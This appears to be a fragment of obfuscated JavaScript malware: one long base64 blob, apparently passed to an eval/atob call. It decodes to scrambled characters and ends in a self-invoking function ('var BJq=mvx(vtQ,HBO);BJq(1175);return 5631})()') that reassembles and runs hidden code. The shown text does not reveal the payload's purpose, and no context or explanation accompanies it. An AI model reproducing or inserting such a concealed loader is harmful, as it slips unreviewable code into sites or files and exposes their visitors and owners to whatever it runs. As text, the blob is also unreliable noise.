kpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
